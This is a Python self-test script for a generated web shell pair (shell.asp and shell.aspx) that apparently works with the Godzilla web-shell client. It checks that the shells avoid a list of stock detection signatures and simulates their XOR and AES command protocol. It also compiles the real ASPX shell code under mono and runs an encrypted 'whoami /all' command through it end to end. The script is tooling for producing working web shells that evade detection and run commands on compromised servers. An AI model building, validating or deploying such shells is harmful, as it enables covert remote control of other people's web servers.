#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Offline self-test for the generated shell pair.

1. static checks on shell.asp / shell.aspx (placeholders, stock signatures)
2. ASP protocol simulation (base64 + XOR + markers)
3. ASPX end-to-end under mono: the actual generated C# code is compiled
   against a stub HttpContext, the stub payload is AES-encrypted and sent
   like the Godzilla client does, and the response is decrypted/verified.

Requires: mcs + mono (mono-mcs package) and pycryptodome.
"""

import base64
import hashlib
import os
import re
import subprocess
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, HERE)

import protocol_ref as ref  # noqa: E402

BUILD = os.path.join(ROOT, "build.json")
ASP = os.path.join(ROOT, "shell.asp")
ASPX = os.path.join(ROOT, "shell.aspx")
ART = os.path.join(ROOT, "artifacts")

FORBIDDEN = [
    "godzilla", "payload", "cshapdynamicpayload", "aspdynamicpayload",
    "assembly.load(", "createinstance(", 'session("payload")',
    "bin.base64", "adodb.stream", "msxml2.domdocument", "rijndaelmanaged",
    "aes.create(", "system.reflection.assembly", "scripting.dictionary",
]

results = []


def check(name, ok, detail=""):
    results.append((name, bool(ok), detail))
    print(("PASS  " if ok else "FAIL  ") + name + (("  [" + detail + "]") if detail else ""))
    return ok


def static_checks():
    cfg = ref.load_build(BUILD)
    for kind, path, prefix in (("asp", ASP, "<%"), ("aspx", ASPX, "<%@ Page Language=\"C#\" EnableSessionState=\"True\"%><%")):
        raw = open(path, "rb").read()
        text = raw.decode("utf-8")
        check("%s: file exists / non-empty" % kind, len(raw) > 0, "%d bytes" % len(raw))
        check("%s: no unresolved placeholders" % kind, not re.search(r"@[A-Z0-9_]+@", text))
        low = text.lower()
        hits = [s for s in FORBIDDEN if s in low]
        check("%s: no stock signature literals" % kind, not hits, ",".join(hits))
        check("%s: starts with expected prefix" % kind, text.startswith(prefix))
        check("%s: no trailing newline" % kind, not text.endswith("\n"))
        check("%s: sha256 recorded" % kind,
              hashlib.sha256(raw).hexdigest() == cfg[kind]["sha256"])
    # key derivation and marker correctness
    a = cfg["asp"]
    check("asp: shell key = md5(raw key)[:16]",
          a["shell_key"] == ref.derive_shell_key(a["key"]), a["shell_key"])
    check("asp: markers derive from md5(pass+shell_key)",
          ref.asp_markers(a["pass"], a["shell_key"]) == (a["markers"]["left"], a["markers"]["right"]))
    x = cfg["aspx"]
    check("aspx: shell key = md5(raw key)[:16]",
          x["shell_key"] == ref.derive_shell_key(x["key"]), x["shell_key"])
    check("aspx: markers derive from md5(pass+shell_key)",
          ref.aspx_markers(x["pass"], x["shell_key"]) == (x["markers"]["left"], x["markers"]["right"]))
    check("aspx: AES key length valid", len(x["shell_key"].encode("ascii")) == 16,
          "%d bytes" % len(x["shell_key"].encode("ascii")))
    return cfg


def lint_asp(path):
    """Small structural lint for the generated VBScript (not a parser)."""
    text = open(path, "r", encoding="utf-8").read()
    body = "\n".join(line.split("'", 1)[0] for line in text.splitlines())
    pairs = [
        (r"(?<!End )\bFunction\b", r"\bEnd Function\b", "Function/End Function"),
        (r"^\s*(?<!End )Sub\b", r"\bEnd Sub\b", "Sub/End Sub"),
        (r"^\s*If\b[^\n]*\bThen\s*$", r"\bEnd If\b", "If/End If"),
        (r"^\s*For\b", r"^\s*Next\b", "For/Next"),
    ]
    ok = True
    details = []
    for a, b, label in pairs:
        na = len(re.findall(a, body, re.I | re.M))
        nb = len(re.findall(b, body, re.I | re.M))
        if na != nb:
            ok = False
            details.append("%s %d!=%d" % (label, na, nb))
    # parenthesis balance per logical line (strings have no parens here)
    depth = 0
    for ch in re.sub(r'"[^"]*"', '""', body):
        if ch == "(":
            depth += 1
        elif ch == ")":
            depth -= 1
        if depth < 0:
            ok = False
            break
    if depth != 0:
        ok = False
        details.append("unbalanced parens")
    if re.search(r"\bOption\s+Explicit\b", body, re.I):
        details.append("Option Explicit present")
        ok = False
    check("asp: VBScript block structure lint", ok, ",".join(details))


def test_asp(cfg):
    lint_asp(ASP)
    c = cfg["asp"]
    key = c["shell_key"].encode("ascii")
    left, right = c["markers"]["left"], c["markers"]["right"]
    payload = (b'<%\r\nFunction run(d)\r\nrun="PONG"\r\nEnd Function\r\n'
               b'Function Base64Encode(s)\r\nBase64Encode=""\r\nEnd Function\r\n%>')

    # 1) first request: client sends payload.asp, loader stores it in Session
    body1 = ref.asp_encode_body(c["pass"], payload, key)
    value1 = body1.split("=", 1)[1]
    import urllib.parse
    stored = ref.asp_decode_value(urllib.parse.unquote_plus(value1), key)
    check("asp: first request decodes to payload text", stored == payload,
          "%d bytes" % len(stored))

    # 2) command request
    cmd = b"\x00\x01whoami\xff"
    value2 = ref.asp_encode_value(cmd, key)
    received = ref.asp_decode_value(value2, key)
    check("asp: command round-trip", received == cmd)

    # 3) response wrap/unwrap
    result = b"RES:" + received
    wrapped = ref.asp_wrap(result, key, left, right)
    check("asp: response markers", wrapped.startswith(left) and wrapped.endswith(right))
    check("asp: response round-trip",
          ref.asp_unwrap(wrapped, key, left, right) == result)

    # 4) vbs one-based loop equivalence for several key lengths
    ok = True
    for n in (1, 4, 16, 31):
        k = bytes(range(65, 65 + n))
        data = bytes(range(256)) * 2
        vb = bytes(
            data[j] ^ k[((j + 1) % n)]
            for j in range(len(data))
        )
        ok = ok and vb == ref.asp_xor(data, k)
    check("asp: XOR schedule matches VBS one-based loop", ok)


def build_harness():
    """Compile the real shell.aspx code against stub Context + stub payload."""
    text = open(ASPX, "r", encoding="utf-8").read()
    d_end = text.find("%>")                       # end of Page directive
    c_start = text.find("<%", d_end + 2)          # start of code block
    c_end = text.rfind("%>")
    code = text[c_start + 2:c_end]
    if "catch(System.Exception){}" in code:
        code = code.replace(
            "catch(System.Exception){}",
            'catch(System.Exception ex){System.Console.Error.WriteLine("SHELL_EX: "+ex.ToString());}',
        )

    os.makedirs(ART, exist_ok=True)
    stub = os.path.join(ART, "payload_stub.dll")
    r = subprocess.run(["mcs", "-target:library", "-out:" + stub,
                        os.path.join(HERE, "payload_stub.cs")],
                       capture_output=True, text=True)
    if r.returncode != 0:
        raise RuntimeError("mcs payload_stub failed:\n" + r.stderr)

    harness = os.path.join(ART, "harness.cs")
    exe = os.path.join(ART, "harness.exe")
    src = r'''
using System;
public class Req { public string value; public string this[string k] { get { return value; } } }
public class Ses {
    public System.Collections.Hashtable h = new System.Collections.Hashtable();
    public object this[object k] { get { return h[k]; } set { h[k] = value; } }
}
public class Resp {
    public System.Text.StringBuilder sb = new System.Text.StringBuilder();
    public void Write(string s) { sb.Append(s); }
}
public class Ctx { public Req Request = new Req(); public Ses Session = new Ses(); public Resp Response = new Resp(); }
public class Harness {
    static void Run(Ctx Context, string body) {
        Context.Request.value = body;
__CODE__
    }
    public static void Main(string[] args) {
        Ctx c = new Ctx();
        Run(c, System.IO.File.ReadAllText(args[0]));
        Run(c, System.IO.File.ReadAllText(args[1]));
        System.Console.Out.Write(c.Response.sb.ToString());
    }
}
'''.replace("__CODE__", code)
    open(harness, "w", encoding="utf-8").write(src)
    r = subprocess.run(["mcs", "-out:" + exe, harness], capture_output=True, text=True)
    if r.returncode != 0:
        raise RuntimeError("mcs harness failed:\n" + r.stderr)
    return exe, stub


def test_aspx(cfg):
    c = cfg["aspx"]
    key = c["shell_key"].encode("ascii")
    left, right = c["markers"]["left"], c["markers"]["right"]

    exe, stub = build_harness()
    check("aspx: mcs compiled generated code + stub payload", os.path.exists(exe))

    payload = open(stub, "rb").read()
    cmd = b"whoami /all"
    req1 = ref.aspx_encode_value(payload, key)
    req2 = ref.aspx_encode_value(cmd, key)
    p1 = os.path.join(ART, "req1.txt")
    p2 = os.path.join(ART, "req2.txt")
    open(p1, "w", encoding="ascii").write(req1)
    open(p2, "w", encoding="ascii").write(req2)

    r = subprocess.run(["mono", exe, p1, p2], capture_output=True)
    if r.returncode != 0:
        check("aspx: mono run", False, r.stderr.decode("utf-8", "replace")[-400:])
        return
    out = r.stdout.decode("ascii", "replace")
    err = r.stderr.decode("utf-8", "replace")
    check("aspx: no exception in generated code", "SHELL_EX:" not in err,
          err.strip().splitlines()[-1] if err.strip() else "")
    check("aspx: response has markers", out.startswith(left) and out.endswith(right))
    expected = b"OK:" + str(len(cmd)).encode() + b":" + cmd
    try:
        got = ref.aspx_unwrap(out, key, left, right)
    except Exception as exc:
        got = b"<unwrap failed: %s>" % str(exc).encode()
    check("aspx: AES response round-trip (client key/IV/markers)",
          got == expected, repr(got[:80]))
    open(os.path.join(ART, "aspx-response.txt"), "w", encoding="ascii").write(out)


def main():
    os.makedirs(ART, exist_ok=True)
    print("== static ==")
    cfg = static_checks()
    print("== ASP protocol ==")
    test_asp(cfg)
    print("== ASPX end-to-end (mono) ==")
    try:
        test_aspx(cfg)
    except Exception as exc:
        check("aspx: harness", False, str(exc)[:400])

    bad = [x for x in results if not x[1]]
    lines = []
    lines.append("shell pair self-test  %s" % ("PASS" if not bad else "FAIL"))
    for name, ok, detail in results:
        lines.append(("PASS  " if ok else "FAIL  ") + name + ("  [" + detail + "]" if detail else ""))
    lines.append("")
    for kind in ("asp", "aspx"):
        c = cfg[kind]
        lines.append("%s: %s  pass=%s key=%s  markers=%s/%s  sha256=%s" % (
            kind, c["file"], c["pass"], c["key"],
            c["markers"]["left"], c["markers"]["right"], c["sha256"]))
    report = "\n".join(lines) + "\n"
    open(os.path.join(ART, "test-report.txt"), "w", encoding="utf-8").write(report)
    print("\n" + report)
    sys.exit(0 if not bad else 1)


if __name__ == "__main__":
    main()
